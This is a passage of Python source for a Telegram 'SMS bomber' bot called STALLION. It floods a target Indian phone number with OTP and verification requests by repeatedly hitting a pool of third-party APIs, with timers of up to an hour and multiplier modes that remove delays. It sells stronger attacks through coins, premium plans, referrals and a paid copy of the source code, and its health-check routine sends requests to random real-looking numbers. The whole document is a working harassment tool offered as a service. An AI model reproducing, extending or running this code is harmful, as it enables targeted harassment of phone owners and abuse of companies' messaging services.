        cursor = self.conn.cursor()
        cursor.execute(
            """
            UPDATE users
            SET total_attacks = COALESCE(total_attacks, 0) + 1,
                daily_attacks = COALESCE(daily_attacks, 0) + 1,
                daily_attack_date = ?
            WHERE user_id = ?
            """,
            (today_str, user_id),
        )
        self._commit_and_sync(f"attack_start:{user_id}", immediate=False)
        self.log_activity(user_id, "ATTACK_STARTED", f"+91 {phone} | {duration}m | {mode_label}")

    def export_to_text(self) -> str:
        lines = []
        sep = "=" * 72
        lines.append(sep)
        lines.append("STALLION PREMIUM BOT — DATABASE EXPORT")
        lines.append(f"Generated : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        lines.append(f"DB File   : {self.db_path}")
        lines.append(sep)

        stats = self.get_stats()
        lines.append("\n[ SUMMARY ]")
        for k, v in stats.items():
            lines.append(f"  {k:22s} : {v}")
        lines.append(f"  {'maintenance_mode':22s} : {'ON' if self.is_maintenance() else 'OFF'}")

        lines.append("\n\n[ SETTINGS ]")
        for r in self.conn.execute("SELECT key, value FROM settings ORDER BY key").fetchall():
            lines.append(f"  {r['key']:30s} = {r['value']}")

        lines.append("\n\n[ USERS ]")
        users = self.conn.execute("SELECT * FROM users ORDER BY user_id").fetchall()
        if not users:
            lines.append("  (no users)")
        for u in users:
            lines.append("-" * 72)
            lines.append(f"  User ID        : {u['user_id']}")
            lines.append(f"  Username       : @{u['username'] or '—'}")
            lines.append(f"  First Name     : {u['first_name'] or '—'}")
            lines.append(f"  Banned         : {'YES' if u['is_banned'] else 'no'}")
            lines.append(f"  Premium Expiry : {u['premium_expiry'] or '—'}")
            lines.append(f"  Coins          : {u['coins'] or 0}")
            lines.append(f"  Referred By    : {u['referred_by'] or '—'}")
            lines.append(f"  Referrals      : {u['referral_count'] or 0}")
            lines.append(f"  Total Attacks  : {u['total_attacks'] or 0}")
            lines.append(f"  Power Modes    : {u['allowed_power_modes'] or '100'}")
            lines.append(f"  Last Gift      : {u['last_daily_gift'] or '—'}")
            lines.append(f"  Created At     : {u['created_at'] or '—'}")

        lines.append("\n\n[ PROTECTED NUMBERS ]")
        nums = self.conn.execute("SELECT * FROM protected_numbers ORDER BY created_at DESC").fetchall()
        if not nums:
            lines.append("  (none)")
        for n in nums:
            lines.append(f"  +91 {n['phone']:12s} | by:{n['added_by']} | reason:{n['reason']} | {n['created_at']}")

        lines.append("\n\n[ FORCE JOIN CHANNELS ]")
        chs = self.conn.execute("SELECT * FROM force_channels ORDER BY id").fetchall()
        if not chs:
            lines.append("  (none)")
        for c in chs:
            lines.append(f"  {c['chat_id']:25s} | title:{c['title'] or '—'} | link:{c['invite_link'] or '—'}")

        lines.append("\n\n[ VOUCHERS ]")
        vouchers = self.conn.execute("SELECT * FROM vouchers ORDER BY created_at DESC").fetchall()
        if not vouchers:
            lines.append("  (none)")
        for v in vouchers:
            lines.append(
                f"  {v['code']:12s} | coins:{v['coins']:6d} | uses_left:{v['uses_left']:3d} "
                f"| expires:{v['expiry_date'] or 'never'} | by:{v['created_by']}"
            )

        lines.append("\n\n[ RECENT ACTIVITY LOGS (last 100) ]")
        logs = self.conn.execute("SELECT * FROM activity_logs ORDER BY id DESC LIMIT 100").fetchall()
        if not logs:
            lines.append("  (none)")
        for l in logs:
            lines.append(f"  [{l['created_at']}] uid:{l['user_id']} | {l['action']} | {l['details'] or ''}")

        lines.append("\n" + sep)
        lines.append("END OF EXPORT")
        lines.append(sep)
        return "\n".join(lines)


# ==========================================
# 💣 BOMBER ENGINE
# ==========================================
class STALLIONBomber:
    def __init__(self):
        self.active_attacks = {}
        self.db = Database(DB_NAME)
        self.user_states = {}

    def is_admin(self, user_id: int) -> bool:
        return user_id == ADMIN_ID

    def is_premium(self, user_id: int) -> bool:
        return self.is_admin(user_id) or self.db.is_premium(user_id)

    def get_max_duration(self, user_id: int) -> int:
        return PREMIUM_DURATION if self.is_premium(user_id) else NORMAL_DURATION

    def get_allowed_power_modes(self, user_id: int) -> list:
        if self.is_admin(user_id):
            return ["100", "200", "300", "max"]
        if not self.is_premium(user_id):
            return ["100"]
        return self.db.get_allowed_power_modes(user_id)

    def get_api_pool_for_user(self, user_id: int):
        pool = list(ALL_APIS)
        if not pool:
            return []
        if self.is_premium(user_id):
            return pool

        allowed_count = max(1, int(len(pool) * NORMAL_API_POWER_RATIO)) if len(pool) >= 2 else 1
        sampled = pool.copy()
        random.shuffle(sampled)
        return sampled[:allowed_count]

    def _prepare_request(self, api: dict, phone: str, duration: int):
        url = api["url"]
        method = api.get("method", "GET").upper()
        headers = dict(
            api.get(
                "headers",
                {
                    "User-Agent": (
                        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/120.0.0.0 Safari/537.36"
                    )
                },
            )
        )
        data = None

        def replace_placeholders(text, p):
            if isinstance(text, str):
                return text.replace("{no}", p).replace("{cc}", "91").replace("{mobile}", p)
            if isinstance(text, dict):
                return {k: replace_placeholders(v, p) for k, v in text.items()}
            if isinstance(text, list):
                return [replace_placeholders(item, p) for item in text]
            return text

        if callable(url):
            url = url(phone, duration)
        else:
            url = replace_placeholders(url, phone)

        if "data" in api and callable(api["data"]):
            data = api["data"](phone, duration)
        elif "body" in api:
            data = replace_placeholders(api["body"], phone)
            if isinstance(data, dict):
                headers.setdefault("Content-Type", "application/json")

        return url, method, headers, data

    async def start_bombing(self, user_id: int, phone: str, duration: int, power: str = "100"):
        if user_id in self.active_attacks:
            return "⚠️ An attack is already running. Use /stop first."

        if self.db.is_number_protected(phone) and not self.is_admin(user_id):
            self.db.log_activity(user_id, "PROTECTED_BLOCK", f"Blocked attempt on +91 {phone}")
            return f"🛡️ This number (+91 {phone}) is protected and cannot be targeted."

        is_prem = self.is_premium(user_id)

        if not is_prem:
            if duration > NORMAL_DURATION:
                duration = NORMAL_DURATION
        else:
            if duration < 1 or duration > PREMIUM_DURATION:
                return f"⚠️ Duration must be between 1 and {PREMIUM_DURATION} minutes."

        allowed = self.get_allowed_power_modes(user_id)
        if power not in POWER_MODES or power not in allowed:
            power = "100"

        coin_cost = 0
        if not is_prem:
            coin_cost = duration * COIN_COST_PER_MINUTE
            if self.db.get_coins(user_id) < coin_cost:
                have = self.db.get_coins(user_id)
                return (
                    f"❌ <b>Insufficient coins!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⏱ Duration: <b>{duration} min</b>\n"
                    f"💵 Cost: <b>{coin_cost} coins</b> ({COIN_COST_PER_MINUTE}/min)\n"
                    f"💰 You have: <b>{have} coins</b>\n"
                    f"📊 Need: <b>{coin_cost - have} more</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"Earn coins via 🎁 Daily Gift or 🎟 Vouchers.\n"
                    f"Or upgrade to 💎 Premium for FREE attacks.\n"
                    f"Contact: {ADMIN_CONTACT}"
                )
            if not self.db.deduct_coins(user_id, coin_cost):
                return "❌ Failed to deduct coins. Try again."

        api_pool = self.get_api_pool_for_user(user_id)
        power_cfg = POWER_MODES[power]
        power_label = power_cfg["label"]

        attack_id = f"atk_{int(time.time())}"
        self.active_attacks[user_id] = {
            "phone": phone, "running": True, "start_time": time.time(),
            "success": 0, "failed": 0, "id": attack_id,
            "api_count": len(api_pool), "power": power,
            "power_mult": power_cfg["mult"], "duration": duration,
        }

        self.db.record_attack_start(user_id, phone, duration, power_label)
        asyncio.create_task(
            self._bomb_worker(user_id, phone, duration, api_pool, power_cfg["mult"], power_cfg["no_sleep"])
        )

        cost_line = (
            f"💰 <b>Cost:</b> {coin_cost} coins (Balance: {self.db.get_coins(user_id)})\n"
            if not is_prem
            else "💰 <b>Cost:</b> FREE (Premium)\n"
        )

        return (
            "🚀 <b>ATTACK LAUNCHED</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Target:</b> +91 <code>{phone}</code>\n"
            f"⏱ <b>Duration:</b> {duration} min(s)\n"
            f"⚡ <b>Power:</b> {power_label}\n"
            f"🔌 <b>APIs:</b> {len(api_pool)} / {len(ALL_APIS)}\n"
            f"{cost_line}"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Use /stop at any time to cancel."
        )

    async def stop_bombing(self, user_id: int):
        if user_id in self.active_attacks:
            self.active_attacks[user_id]["running"] = False
            stats = self.active_attacks.pop(user_id)
            elapsed = int(time.time() - stats["start_time"])
            self.db.log_activity(
                user_id, "ATTACK_STOPPED",
                f"+91 {stats['phone']} | ok={stats['success']} fail={stats['failed']} elapsed={elapsed}s",
            )
            return (
                "🛑 <b>ATTACK STOPPED</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"🎯 <b>Target:</b> +91 <code>{stats['phone']}</code>\n"
                f"✅ <b>Sent:</b> {stats['success']}  |  ❌ <b>Failed:</b> {stats['failed']}\n"
                f"⏳ <b>Elapsed:</b> {elapsed}s"
            )
        return "ℹ️ You do not have an active attack running."

    async def _bomb_worker(self, user_id, phone, duration, api_pool, power_mult=1, no_sleep=False):
        end_time = time.time() + (duration * 60)
        semaphore = asyncio.Semaphore(MAX_CONCURRENT_REQUESTS)

        try:
            async with aiohttp.ClientSession() as session:
                while (
                    user_id in self.active_attacks
                    and self.active_attacks[user_id]["running"]
                    and time.time() < end_time
                ):
                    if not api_pool:
                        await asyncio.sleep(2)
                        continue

                    tasks = []
                    for api in api_pool:
                        if not self.active_attacks.get(user_id, {}).get("running"):
                            break
                        for _ in range(max(1, int(power_mult))):
                            try:
                                url, method, headers, data = self._prepare_request(api, phone, duration)
                                tasks.append(
                                    self._send_safe_request(semaphore, session, url, method, headers, data, user_id)
                                )
                            except Exception as e:
                                logger.debug("Skipping API %s: %s", api.get("name", "unknown"), e)

                    if tasks:
                        await asyncio.gather(*tasks)

                    if no_sleep:
                        await asyncio.sleep(0.05)
                    else:
                        await asyncio.sleep(1.5)
        finally:
            if user_id in self.active_attacks:
                finished = self.active_attacks.pop(user_id)
                self.db.log_activity(
                    user_id, "ATTACK_COMPLETED",
                    f"+91 {phone} | ok={finished['success']} fail={finished['failed']}",
                )

    async def _send_safe_request(self, semaphore, session, url, method, headers, data, user_id):
        if user_id not in self.active_attacks:
            return

        async with semaphore:
            success = False
            try:
                timeout = aiohttp.ClientTimeout(total=5)
                if method == "POST":
                    if isinstance(data, dict):
                        async with session.post(url, headers=headers, json=data, timeout=timeout) as resp:
                            success = resp.status in (200, 201, 202, 204)
                    else:
                        async with session.post(url, headers=headers, data=data, timeout=timeout) as resp:
                            success = resp.status in (200, 201, 202, 204)
                else:
                    async with session.get(url, headers=headers, timeout=timeout) as resp:
                        success = resp.status in (200, 201, 202, 204)
            except Exception:
                success = False

            if user_id in self.active_attacks:
                if success:
                    self.active_attacks[user_id]["success"] += 1
                else:
                    self.active_attacks[user_id]["failed"] += 1

    def get_active_attacks_snapshot(self):
        now = time.time()
        out = []
        for uid, d in list(self.active_attacks.items()):
            row = self.db.get_user(uid)
            uname = row["username"] if row else None
            fname = row["first_name"] if row else None
            elapsed = int(now - d["start_time"])
            total = int(d.get("duration", 0)) * 60
            remaining = max(0, total - elapsed)
            started_at = datetime.fromtimestamp(d["start_time"]).strftime("%H:%M:%S")
            out.append({
                "user_id": uid, "username": uname, "first_name": fname,
                "phone": d["phone"], "duration": d.get("duration", 0),
                "elapsed": elapsed, "remaining": remaining,
                "success": d.get("success", 0), "failed": d.get("failed", 0),
                "power": d.get("power", "100"), "started_at": started_at,
            })
        return out

    async def check_apis(self):
        working = []
        broken = []
        if not ALL_APIS:
            return working, broken
        test_number = "9" + "".join(random.choices("0123456789", k=9))
        async with aiohttp.ClientSession() as session:
            for api in ALL_APIS:
                name = api.get("name", "unnamed")
                try:
                    url, method, headers, data = self._prepare_request(api, test_number, 1)
                    timeout = aiohttp.ClientTimeout(total=6)
                    ok = False
                    status_code = 0
                    if method == "POST":
                        if isinstance(data, dict):
                            async with session.post(url, headers=headers, json=data, timeout=timeout) as resp:
                                status_code = resp.status
                                ok = resp.status in (200, 201, 202, 204)
                        else:
                            async with session.post(url, headers=headers, data=data, timeout=timeout) as resp:
                                status_code = resp.status
                                ok = resp.status in (200, 201, 202, 204)
                    else:
                        async with session.get(url, headers=headers, timeout=timeout) as resp:
                            status_code = resp.status
                            ok = resp.status in (200, 201, 202, 204)

                    if ok:
                        working.append({"name": name, "status": status_code})
                    else:
                        broken.append({"name": name, "status": status_code, "error": "bad-status"})
                except Exception as e:
                    broken.append({"name": name, "status": 0, "error": type(e).__name__})
        return working, broken


# ==========================================
# 🛡️ ACCESS CONTROL & UI HELPERS
# ==========================================
hosting.start_web_server()
hosting.configure(DB_NAME)
hosting.restore_on_boot()
hosting.start_background_workers()

bomber = STALLIONBomber()


def main_reply_keyboard(user_id: int) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Launch Attack"), KeyboardButton("🛑 Stop Attack")],
        [KeyboardButton("💎 Premium Plans"), KeyboardButton("💼 Wallet & Coins")],
        [KeyboardButton("👤 Account & Referrals")],
    ]
    if bomber.is_admin(user_id):
        rows.append([KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)


def main_inline_keyboard(user_id: int) -> InlineKeyboardMarkup:
    rows = [
        [
            InlineKeyboardButton("🚀 Launch Attack", callback_data="menu_attack"),
            InlineKeyboardButton("💎 Premium Plans", callback_data="menu_premium"),
        ],
        [
            InlineKeyboardButton("💼 Wallet & Coins", callback_data="menu_wallet"),
            InlineKeyboardButton("👤 My Account", callback_data="menu_account"),
        ],
        [InlineKeyboardButton("🎁 Referral Link", callback_data="menu_referral")],
    ]
    if bomber.is_admin(user_id):
        rows.append([InlineKeyboardButton("🛠 Admin Panel", callback_data="admin_panel")])
    return InlineKeyboardMarkup(rows)


async def check_force_join(bot, user_id: int):
    if bomber.is_admin(user_id):
        return True, []

    channels = bomber.db.get_force_channels()
    if not channels:
        return True, []

    missing = []
    for ch in channels:
        chat_id_raw = ch["chat_id"]
        try:
            lookup_id = int(chat_id_raw) if str(chat_id_raw).lstrip("-").isdigit() else chat_id_raw
            member = await bot.get_chat_member(chat_id=lookup_id, user_id=user_id)
            if member.status in ("left", "kicked"):
                missing.append(ch)
        except Exception as e:
            logger.warning("Force-join check failed for %s: %s", chat_id_raw, e)
            missing.append(ch)

    return len(missing) == 0, missing


def build_force_join_markup(missing_channels) -> InlineKeyboardMarkup:
    buttons = []
    for idx, ch in enumerate(missing_channels, start=1):
        title = ch["title"] or f"Channel {idx}"
        link = ch["invite_link"]
        if not link and str(ch["chat_id"]).startswith("@"):
            link = f"https://t.me/{str(ch['chat_id']).lstrip('@')}"
        if link:
            buttons.append([InlineKeyboardButton(f"📢 Join {title}", url=link)])
    buttons.append([InlineKeyboardButton("✅ Joined — Verify", callback_data="verify_join")])
    return InlineKeyboardMarkup(buttons)


async def ensure_user_allowed(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    user = update.effective_user
    if not user:
        return False

    user_id = user.id

    if bomber.db.is_maintenance() and not bomber.is_admin(user_id):
        text = (
            "🛠 <b>MAINTENANCE MODE</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "The bot is currently under maintenance.\n"
            "Please try again later.\n\n"
            f"📩 Contact: {ADMIN_CONTACT}"
        )
        if update.callback_query:
            try:
                await update.callback_query.message.reply_text(text, parse_mode="HTML")
            except Exception:
                pass
        elif update.message:
            await update.message.reply_text(text, parse_mode="HTML")
        return False

    if bomber.db.is_banned(user_id) and not bomber.is_admin(user_id):
        text = (
            "🚫 Your account has been banned from using this bot.\n"
            f"Contact: {ADMIN_CONTACT}"
        )
        if update.callback_query:
            try:
                await update.callback_query.message.reply_text(text)
            except Exception:
                pass
        elif update.message:
            await update.message.reply_text(text)
        return False

    joined, missing = await check_force_join(context.bot, user_id)
    if not joined:
        text = "🔒 Please join our required channel(s) below to continue:"
        markup = build_force_join_markup(missing)
        if update.callback_query:
            try:
                await update.callback_query.message.reply_text(text, reply_markup=markup)
            except Exception:
                pass
        elif update.message:
            await update.message.reply_text(text, reply_markup=markup)
        return False

    return True


def format_account_text(user) -> str:
    uid = user.id
    is_prem = bomber.is_premium(uid)
    expiry = bomber.db.get_premium_expiry(uid)
    row = bomber.db.get_user(uid)
    coins = bomber.db.get_coins(uid)
    ref_count = row["referral_count"] if row else 0
    total_attacks = row["total_attacks"] if row else 0

    if bomber.is_admin(uid):
        tier_label = "👑 Admin (Unlimited)"
        attack_label = "Unlimited timer | FREE"
        power_label = "100 / 200 / 300 / MAX"
    elif is_prem and expiry:
        tier_label = f"💎 Premium (Expires {expiry.strftime('%Y-%m-%d %H:%M')})"
        attack_label = f"Custom Timer up to {PREMIUM_DURATION} min | FREE attacks"
        allowed = bomber.get_allowed_power_modes(uid)
        power_label = " / ".join(f"{m}%" if m != "max" else "MAX" for m in allowed)
    else:
        tier_label = "🆓 Free / Normal"
        attack_label = f"{NORMAL_DURATION} min max | {COIN_COST_PER_MINUTE} coins/min"
        power_label = "50% Standard API Pool"

    return (
        "👤 <b>ACCOUNT OVERVIEW</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
        f"🏷 <b>Plan:</b> {tier_label}\n"
        f"💰 <b>Coins:</b> {coins}\n"
        f"⚡ <b>Power Access:</b> {power_label}\n"
        f"📊 <b>Attack Mode:</b> {attack_label}\n"
        f"🎯 <b>Total Attacks:</b> {total_attacks}\n"
        f"🎁 <b>Completed Referrals:</b> {ref_count}\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )


def format_premium_plans_text() -> str:
    lines = [
        "💎 <b>PREMIUM PLANS & PERKS</b>",
        "━━━━━━━━━━━━━━━━━━━━",
    ]
    for key, pkg in PURCHASE_CATALOG.items():
        if pkg.get("days", 0) > 0:
            lines.append(f"• <b>{pkg['name']}</b> — <b>{bomber.db.get_price(key)}</b> ({pkg['days']} days)")
    lines.append(f"• <b>{PURCHASE_CATALOG['src']['name']}</b> — <b>{bomber.db.get_price('src')}</b>")
    lines.extend([
        "━━━━━━━━━━━━━━━━━━━━",
        "✨ <b>What You Unlock:</b>",
        f"• Custom attack timer up to {PREMIUM_DURATION} min (1 hour max)",
        "• 100% full API power (vs 50% on Free)",
        "• 🆓 FREE attacks (no coin cost)",
        "• ⚡ Configurable power multipliers (set by Admin)",
        "",
        f"💡 <i>Tip: Invite 1 friend via your referral link to earn {REFERRAL_REWARD_HOURS}h of Premium free!</i>",
        f"📩 Contact Admin: {ADMIN_CONTACT}",
    ])
    return "\n".join(lines)


# ==========================================
# 🎮 USER COMMANDS & CALLBACKS
# ==========================================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user:
        return

    referrer_id = None
    if context.args:
        arg = context.args[0].strip()
        if arg.startswith("ref_") and arg[4:].isdigit():
            referrer_id = int(arg[4:])

    reward = bomber.db.add_user(user.id, user.username, user.first_name, referrer_id=referrer_id)
    if reward:
        try:
            await context.bot.send_message(
                chat_id=reward["referrer_id"],
                text=(
                    f"🎉 <b>Referral Reward Unlocked!</b>\n"
                    f"Someone joined using your invite link.\n"
                    f"You received <b>+{REFERRAL_REWARD_HOURS} hour</b> of Premium access "
                    f"(expires {reward['new_expiry'].strftime('%Y-%m-%d %H:%M')})."
                ),
                parse_mode="HTML",
            )
        except Exception:
            pass

    if not await ensure_user_allowed(update, context):
        return

    bomber.user_states.pop(user.id, None)

    coins = bomber.db.get_coins(user.id)
    welcome_text = (
        f"👋 Welcome, <b>{user.first_name or 'User'}</b>!\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "⚡ Fast, clean, and structured control panel.\n"
        f"🔌 Loaded APIs: <b>{len(ALL_APIS)}</b>\n"
        f"💰 Your Coins: <b>{coins}</b>\n"
        f"📩 Admin: {ADMIN_CONTACT}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "Choose an action below:"
    )

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(
                welcome_text, reply_markup=main_inline_keyboard(user.id), parse_mode="HTML"
            )
        except Exception:
            await update.callback_query.message.reply_text(
                welcome_text, reply_markup=main_inline_keyboard(user.id), parse_mode="HTML"
            )
    else:
        await update.message.reply_text(welcome_text, reply_markup=main_reply_keyboard(user.id), parse_mode="HTML")
        await update.message.reply_text("Quick Menu:", reply_markup=main_inline_keyboard(user.id))


async def show_attack_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not await ensure_user_allowed(update, context):
        return

    is_prem = bomber.is_premium(user_id)
    if is_prem:
        rows = [
            [
                InlineKeyboardButton("15 Min", callback_data="dur_15"),
                InlineKeyboardButton("30 Min", callback_data="dur_30"),
                InlineKeyboardButton("60 Min", callback_data="dur_60"),
            ],
            [InlineKeyboardButton(f"✏️ Custom Timer (1–{PREMIUM_DURATION} Min)", callback_data="dur_custom")],
            [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
        ]
        text = (
            "🚀 <b>LAUNCH ATTACK (PREMIUM MODE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"Max duration: <b>{PREMIUM_DURATION} minutes</b>\n"
            "Select a preset duration or enter a custom timer in minutes.\n"
            "Next: choose your ⚡ power multiplier."
        )
    else:
        coins = bomber.db.get_coins(user_id)
        cost = NORMAL_DURATION * COIN_COST_PER_MINUTE
        rows = [
            [InlineKeyboardButton(f"⏱ {NORMAL_DURATION} Min ({cost} coins)", callback_data=f"dur_{NORMAL_DURATION}")],
            [InlineKeyboardButton("💼 Earn Coins", callback_data="menu_wallet")],
            [InlineKeyboardButton("💎 Upgrade for Custom Timer", callback_data="menu_premium")],
            [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
        ]
        text = (
            "🚀 <b>LAUNCH ATTACK (FREE MODE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"⏱ Max Duration: <b>{NORMAL_DURATION} minutes</b>\n"
            f"💵 Attack Cost: <b>{cost} coins</b> ({COIN_COST_PER_MINUTE}/min)\n"
            f"💰 Your Balance: <b>{coins} coins</b>\n"
            f"⚡ API Power: <b>50%</b>\n"
            "━━━━━━━━━━━━━━━━━━━━"
        )

    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_power_menu(update: Update, context: ContextTypes.DEFAULT_TYPE, duration: int):
    user_id = update.effective_user.id
    allowed = bomber.get_allowed_power_modes(user_id)

    rows = []
    for mode in allowed:
        cfg = POWER_MODES[mode]
        rows.append([InlineKeyboardButton(cfg["label"], callback_data=f"power_{mode}")])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="menu_attack")])

    text = (
        "⚡ <b>SELECT POWER MODE</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ <b>Duration:</b> {duration} minutes\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "• <b>100%</b> — Standard rate (1× per API/cycle)\n"
    )
    if "200" in allowed:
        text += "• <b>200%</b> — 2× requests per API/cycle\n"
    if "300" in allowed:
        text += "• <b>300%</b> — 3× requests per API/cycle\n"
    if "max" in allowed:
        text += "• <b>🔥 OWNER MAX</b> — 3× + continuous (no sleep between cycles)\n"
    text += "\n<i>All modes fire the full API pool (Premium).</i>"

    markup = InlineKeyboardMarkup(rows)
    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_premium_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return

    rows = []
    pkg_buttons = []
    for key, pkg in PURCHASE_CATALOG.items():
        if pkg.get("days", 0) > 0:
            pkg_buttons.append(
                InlineKeyboardButton(
                    f"{pkg['name']} ({bomber.db.get_price(key)})",
                    callback_data=f"pkg_{key}",
                )
            )
    for i in range(0, len(pkg_buttons), 2):
        rows.append(pkg_buttons[i:i + 2])

    rows.append([InlineKeyboardButton(f"💻 Buy Bot Source ({bomber.db.get_price('src')})", callback_data="buy_src")])
    rows.append([InlineKeyboardButton("🎁 Earn Free Premium via Referral", callback_data="menu_referral")])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="menu_home")])

    text = format_premium_plans_text()
    markup = InlineKeyboardMarkup(rows)

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_referral_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return

    bot_username = context.bot.username or "YourBot"
    ref_link = f"https://t.me/{bot_username}?start=ref_{user.id}"
    row = bomber.db.get_user(user.id)
    ref_count = row["referral_count"] if row else 0

    text = (
        "🎁 <b>REFERRAL PROGRAM</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• Reward: <b>+{REFERRAL_REWARD_HOURS} Hour Premium</b> per 1 referral\n"
        f"• Your Referrals: <b>{ref_count}</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🔗 <b>Your Invite Link:</b>\n<code>{ref_link}</code>"
    )
    markup = InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="menu_home")]])

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_account_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return

    text = format_account_text(user)
    markup = InlineKeyboardMarkup([
        [InlineKeyboardButton("💼 Wallet", callback_data="menu_wallet"), InlineKeyboardButton("💎 Plans", callback_data="menu_premium")],
        [InlineKeyboardButton("🎁 Referrals", callback_data="menu_referral")],
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
    ])

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def show_wallet_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not await ensure_user_allowed(update, context):
        return

    user_id = user.id
    coins = bomber.db.get_coins(user_id)
    can_gift = bomber.db.can_claim_daily_gift(user_id)
    gift_status = "✅ Available" if can_gift else "⏳ Claimed today"
    is_prem = bomber.is_premium(user_id)

    cost_line = (
        "• 💎 Premium: attacks are <b>FREE</b>\n"
        if is_prem
        else f"• 🆓 Normal: <b>{COIN_COST_PER_MINUTE} coins/minute</b>\n"
    )

    text = (
        "💼 <b>WALLET & COINS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"💰 <b>Balance:</b> {coins} coins\n"
        f"🎁 <b>Daily Gift:</b> {gift_status} (+{DAILY_GIFT_COINS} coins)\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{cost_line}"
        "• 🎟 Redeem vouchers from admin to earn coins\n"
        "━━━━━━━━━━━━━━━━━━━━"
    )

    rows = [
        [InlineKeyboardButton(f"🎁 Claim Daily Gift (+{DAILY_GIFT_COINS})", callback_data="wallet_daily_gift")],
        [InlineKeyboardButton("🎟 Redeem Voucher", callback_data="wallet_redeem_voucher")],
        [InlineKeyboardButton("⬅️ Back", callback_data="menu_home")],
    ]
    markup = InlineKeyboardMarkup(rows)

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(text, reply_markup=markup, parse_mode="HTML")
        except Exception:
            await update.callback_query.message.reply_text(text, reply_markup=markup, parse_mode="HTML")
    else:
        await update.message.reply_text(text, reply_markup=markup, parse_mode="HTML")


async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    msg = await bomber.stop_bombing(update.effective_user.id)
    await update.message.reply_text(msg, parse_mode="HTML")


async def ping_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    t0 = time.time()
    msg = await update.message.reply_text("🏓 Pinging...")
    latency_ms = (time.time() - t0) * 1000
    await msg.edit_text(
        f"🏓 <b>Pong!</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Bot Latency:</b> {latency_ms:.0f} ms\n"
        f"🕒 <b>Timestamp:</b> {datetime.now().strftime('%H:%M:%S')}",
        parse_mode="HTML",
    )


async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await ensure_user_allowed(update, context):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/redeem &lt;voucher_code&gt;</code>", parse_mode="HTML")
        return

    code = context.args[0].strip().upper()
    result = bomber.db.redeem_voucher(code, update.effective_user.id)

    if "error" in result:
        error_msgs = {
            "not_found": "❌ Voucher code not found.",
            "expired": "❌ This voucher has expired.",
            "used_up": "❌ This voucher has been fully used up.",
            "already_redeemed": "❌ You've already redeemed this voucher.",
        }
        await update.message.reply_text(error_msgs.get(result["error"], "❌ Invalid voucher."))
        return

